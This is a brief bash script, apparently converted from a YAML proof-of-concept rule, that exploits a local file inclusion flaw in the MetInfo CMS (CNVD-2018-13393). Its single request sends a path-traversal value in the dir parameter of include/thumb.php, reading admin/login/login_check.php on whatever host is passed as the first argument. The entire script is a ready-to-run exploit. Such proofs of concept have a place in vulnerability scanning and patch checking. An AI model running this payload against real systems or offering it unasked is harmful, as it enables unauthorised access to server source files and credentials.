#!/bin/bash
# Converted from pocs\metinfo-lfi-cnvd-2018-13393.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/include/thumb.php?dir=http\..\admin\login\login_check.php"
